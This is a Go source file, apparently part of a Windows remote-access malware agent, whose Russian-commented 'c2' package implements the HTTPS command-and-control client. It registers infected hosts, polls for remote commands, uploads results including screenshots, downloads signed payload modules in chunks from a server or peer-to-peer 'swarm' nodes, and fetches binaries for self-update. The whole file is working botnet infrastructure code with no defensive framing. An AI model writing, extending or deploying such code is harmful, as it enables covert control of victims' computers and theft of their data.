//go:build windows

// Package c2 — HTTPS-транспорт агента (poll/result, модули).
package c2

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"time"
)

// Task — задача с сервера.
type Task struct {
	ID   string          `json:"id"`
	Cmd  string          `json:"cmd"`
	Args json.RawMessage `json:"args"`
}

// Str возвращает аргумент как строку (если это строка).
func (t *Task) Str() string {
	if len(t.Args) == 0 {
		return ""
	}
	var s string
	if err := json.Unmarshal(t.Args, &s); err != nil {
		return ""
	}
	return s
}

// Result — ответ на задачу.
type Result struct {
	TaskID string `json:"task_id"`
	Index  int    `json:"index,omitempty"` // номер части (скриншоты)
	Total  int    `json:"total,omitempty"` // всего частей
	Output any    `json:"output,omitempty"`
	Error  string `json:"error,omitempty"`
}

type nextResp struct {
	Task *Task `json:"task"`
}

type registerResp struct {
	ID    string `json:"id"`
	Token string `json:"token"`
}

// StatusError — ответ сервера не 200.
type StatusError struct {
	Code int
	Msg  string
}

func (e *StatusError) Error() string {
	return fmt.Sprintf("http %d: %s", e.Code, e.Msg)
}

// Client — базовый HTTPS-клиент C2.
type Client struct {
	base   string
	secret string
	key    string // per-agent токен из register
	http   *http.Client
}

func New(base, secret string) *Client {
	return &Client{
		base:   base,
		secret: secret,
		http: &http.Client{
			Timeout: 30 * time.Second,
			Transport: &http.Transport{
				DialContext:         (&net.Dialer{Timeout: 10 * time.Second}).DialContext,
				MaxIdleConns:        4,
				IdleConnTimeout:     90 * time.Second,
				TLSHandshakeTimeout: 10 * time.Second,
			},
		},
	}
}

// SetKey задаёт per-agent токен (подставляется в X-Key).
func (c *Client) SetKey(key string) { c.key = key }

// Key — текущий per-agent токен.
func (c *Client) Key() string { return c.key }

func (c *Client) send(req *http.Request, timeout time.Duration) ([]byte, error) {
	client := &http.Client{Timeout: timeout, Transport: c.http.Transport}
	resp, err := client.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		msg, _ := io.ReadAll(io.LimitReader(resp.Body, 512))
		return nil, &StatusError{Code: resp.StatusCode, Msg: string(bytes.TrimSpace(msg))}
	}
	return io.ReadAll(resp.Body)
}

func (c *Client) do(method, path string, body any, out any) error {
	var rd io.Reader
	if body != nil {
		raw, err := json.Marshal(body)
		if err != nil {
			return err
		}
		rd = bytes.NewReader(raw)
	}
	req, err := http.NewRequest(method, c.base+path, rd)
	if err != nil {
		return err
	}
	if c.key != "" {
		req.Header.Set("X-Key", c.key)
	} else {
		req.Header.Set("X-Secret", c.secret)
	}
	if body != nil {
		req.Header.Set("Content-Type", "application/json")
	}
	resp, err := c.http.Do(req)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		msg, _ := io.ReadAll(io.LimitReader(resp.Body, 512))
		return &StatusError{Code: resp.StatusCode, Msg: string(bytes.TrimSpace(msg))}
	}
	if out == nil {
		_, _ = io.Copy(io.Discard, resp.Body)
		return nil
	}
	return json.NewDecoder(resp.Body).Decode(out)
}

// Register — отправка инфо, возвращает id и персональный токен.
func (c *Client) Register(info any) (id, token string, err error) {
	var out registerResp
	if err := c.PostJSON("/api/register", info, &out); err != nil {
		return "", "", err
	}
	if out.ID == "" || out.Token == "" {
		return "", "", fmt.Errorf("register: empty id/token")
	}
	return out.ID, out.Token, nil
}

func (c *Client) PostJSON(path string, body any, out any) error {
	return c.do(http.MethodPost, path, body, out)
}

func (c *Client) PostResult(agentID string, r Result) error {
	err := c.do(http.MethodPost, "/api/result/"+agentID, r, nil)
	for i := 0; i < 2 && err != nil; i++ {
		var se *StatusError
		if errors.As(err, &se) && se.Code < 500 && se.Code != 429 {
			return err // 4xx — повторять бессмысленно
		}
		time.Sleep(time.Duration(2+i*3) * time.Second)
		err = c.do(http.MethodPost, "/api/result/"+agentID, r, nil)
	}
	return err
}

// NextTask забирает следующую задачу или nil.
func (c *Client) NextTask(agentID string) (*Task, error) {
	var out nextResp
	if err := c.do(http.MethodGet, "/api/task/"+agentID, nil, &out); err != nil {
		return nil, err
	}
	return out.Task, nil
}

// ModuleManifest — подписанный манифест модуля (поля протокола SWARM).
type ModuleManifest struct {
	ModuleID  string `json:"module_id"`
	Name      string `json:"name"`
	Version   string `json:"version"`
	Kind      string `json:"kind"`
	Size      int64  `json:"size"`
	ChunkSize int    `json:"chunk_size"`
	Chunks    int    `json:"chunks"`
	TreeHash  string `json:"tree_hash"`
	Pub       string `json:"pub"`
	Sig       string `json:"sig"`
	Hashes    string `json:"hashes"` // base64(JSON []string) — как в подписи
}

// Peer — сид-борд: его id и публичный адрес (может быть пустым — тогда только через сервер).
type Peer struct {
	ID   string `json:"id"`
	Base string `json:"base"`
}

// Meta — манифест + карта чанк → узлы.
type Meta struct {
	Manifest  ModuleManifest    `json:"manifest"`
	Peers     map[string][]Peer `json:"peers"`
	ServerHas bool              `json:"server_has"`
}

// ModuleMeta запрашивает манифест и маршруты у сервера.
func (c *Client) ModuleMeta(moduleID string) (*Meta, error) {
	var out Meta
	if err := c.do(http.MethodGet, "/api/swarm/meta/"+moduleID, nil, &out); err != nil {
		return nil, err
	}
	if out.Peers == nil {
		out.Peers = map[string][]Peer{}
	}
	return &out, nil
}

// FetchChunk качает чанк у сервера.
func (c *Client) FetchChunk(moduleID string, n int) ([]byte, error) {
	req, err := http.NewRequest(http.MethodGet, fmt.Sprintf("%s/api/swarm/chunk/%s/%d", c.base, moduleID, n), nil)
	if err != nil {
		return nil, err
	}
	if c.key != "" {
		req.Header.Set("X-Key", c.key)
	} else {
		req.Header.Set("X-Secret", c.secret)
	}
	return c.send(req, 30*time.Second)
}

// FetchChunkFrom качает чанк с другого адреса сервера. Авторизация — свой X-Key,
// иначе (свежий агент без токена) — общий секрет рукопожатия.
func (c *Client) FetchChunkFrom(moduleID string, n int, base, key string) ([]byte, error) {
	req, err := http.NewRequest(http.MethodGet, fmt.Sprintf("%s/c/%s/%d", base, moduleID, n), nil)
	if err != nil {
		return nil, err
	}
	if c.key != "" {
		req.Header.Set("X-Key", c.key)
	} else if key != "" {
		req.Header.Set("X-Key", key)
	} else {
		req.Header.Set("X-Secret", c.secret)
	}
	return c.send(req, 15*time.Second)
}

// GetBinaryCtx — GET байт с таймаутом контекста (самообновление).
func (c *Client) GetBinaryCtx(ctx context.Context, path string) ([]byte, error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, c.base+path, nil)
	if err != nil {
		return nil, err
	}
	if c.key != "" {
		req.Header.Set("X-Key", c.key)
	} else {
		req.Header.Set("X-Secret", c.secret)
	}
	return c.send(req, 2*time.Minute)
}

// Announce заявляет чанки, которые агент держит.
func (c *Client) Announce(agentID, moduleID string, chunks []int) error {
	return c.PostJSON("/api/swarm/announce/"+agentID, map[string]any{"module_id": moduleID, "chunks": chunks}, nil)
}

// Serve — отметка «работаю сид-бордом»; base — собственный публичный адрес, если есть.
func (c *Client) Serve(agentID, base string) error {
	path := "/api/swarm/serve/" + agentID
	if base != "" {
		path += "?base=" + url.QueryEscape(base)
	}
	return c.PostJSON(path, nil, nil)
}
